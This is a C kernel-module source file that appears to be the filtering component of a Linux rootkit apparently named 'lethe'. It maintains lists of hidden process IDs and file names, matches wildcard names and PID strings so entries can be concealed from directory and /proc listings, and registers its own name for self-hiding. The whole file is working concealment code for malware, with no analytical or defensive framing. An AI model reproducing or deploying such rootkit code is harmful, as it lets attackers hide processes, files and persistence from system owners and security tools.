#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/string.h>
#include <linux/sched.h>
#include <linux/pid.h>

#include "sys_hooks.h"

#define MAX_PIDS   16
#define MAX_HIDDEN 32
#define MAX_NAME   64

static int hidden_pids[MAX_PIDS];
static char hidden_pid_strs[MAX_PIDS][12];
static int n_hidden_pids;

static char hidden_names[MAX_HIDDEN][MAX_NAME];
static int n_hidden;

void filters_remove_pid(pid_t pid)
{
	int p = (int)pid;
	int i;

	for (i = 0; i < n_hidden_pids; i++) {
		if (hidden_pids[i] == p) {
			n_hidden_pids--;
			if (i < n_hidden_pids) {
				hidden_pids[i] = hidden_pids[n_hidden_pids];
				memcpy(hidden_pid_strs[i],
				       hidden_pid_strs[n_hidden_pids], 12);
			}
			hidden_pids[n_hidden_pids] = 0;
			hidden_pid_strs[n_hidden_pids][0] = '\0';
			return;
		}
	}
}

void filters_add_pid(pid_t pid)
{
	int p = (int)pid;
	int i;

	if (n_hidden_pids >= MAX_PIDS || p <= 0)
		return;
	for (i = 0; i < n_hidden_pids; i++)
		if (hidden_pids[i] == p)
			return;
	hidden_pids[n_hidden_pids] = p;
	snprintf(hidden_pid_strs[n_hidden_pids],
		sizeof(hidden_pid_strs[0]), "%d", p);
	n_hidden_pids++;
}

void filters_add_name(const char *name)
{
	int i;

	if (!name || !*name || n_hidden >= MAX_HIDDEN)
		return;
	for (i = 0; i < n_hidden; i++)
		if (!strcmp(hidden_names[i], name))
			return;
	strscpy(hidden_names[n_hidden++], name, MAX_NAME);
}

void filters_remove_name(const char *name)
{
	int i;

	for (i = 0; i < n_hidden; i++) {
		if (!strcmp(hidden_names[i], name)) {
			n_hidden--;
			if (i < n_hidden)
				memcpy(hidden_names[i], hidden_names[n_hidden],
				       MAX_NAME);
			hidden_names[n_hidden][0] = '\0';
			return;
		}
	}
}

void filters_init(void)
{
	n_hidden_pids = 0;
	n_hidden = 0;
}

void filters_hide_self(void)
{
	filters_add_name("lethe");
}

const char *path_last(const char *path)
{
	const char *s = strrchr(path, '/');
	return s ? s + 1 : path;
}

bool pid_is_hidden(pid_t pid)
{
	int i;

	for (i = 0; i < n_hidden_pids; i++)
		if (hidden_pids[i] == (int)pid)
			return true;
	return false;
}

int name_is_hidden(const char *name)
{
	int i;

	if (!name || !*name)
		return 0;
	for (i = 0; i < n_hidden_pids; i++)
		if (!strcmp(name, hidden_pid_strs[i]))
			return 1;
	return file_is_hidden(name);
}

int hidden_running_count(void)
{
	int i, count = 0;

	for (i = 0; i < n_hidden_pids; i++) {
		struct pid *pidp = find_get_pid(hidden_pids[i]);

		if (pidp) {
			struct task_struct *t = get_pid_task(pidp, PIDTYPE_TGID);
			if (t) {
				if (READ_ONCE(t->__state) == TASK_RUNNING)
					count++;
				put_task_struct(t);
			}
			put_pid(pidp);
		}
	}
	return count;
}

pid_t parse_decimal_pid(const char **pp)
{
	pid_t pid = 0;

	while (**pp >= '0' && **pp <= '9')
		pid = pid * 10 + (*(*pp)++ - '0');
	return pid;
}

int file_is_hidden(const char *name)
{
	int i;
	size_t slen;

	if (!name || !*name)
		return 0;
	for (i = 0; i < n_hidden; i++) {
		slen = strlen(hidden_names[i]);
		if (!slen)
			continue;
		if (hidden_names[i][slen - 1] == '*') {
			if (!strncmp(name, hidden_names[i], slen - 1))
				return 1;
		} else {
			if (!strcmp(name, hidden_names[i]))
				return 1;
		}
	}
	return 0;
}
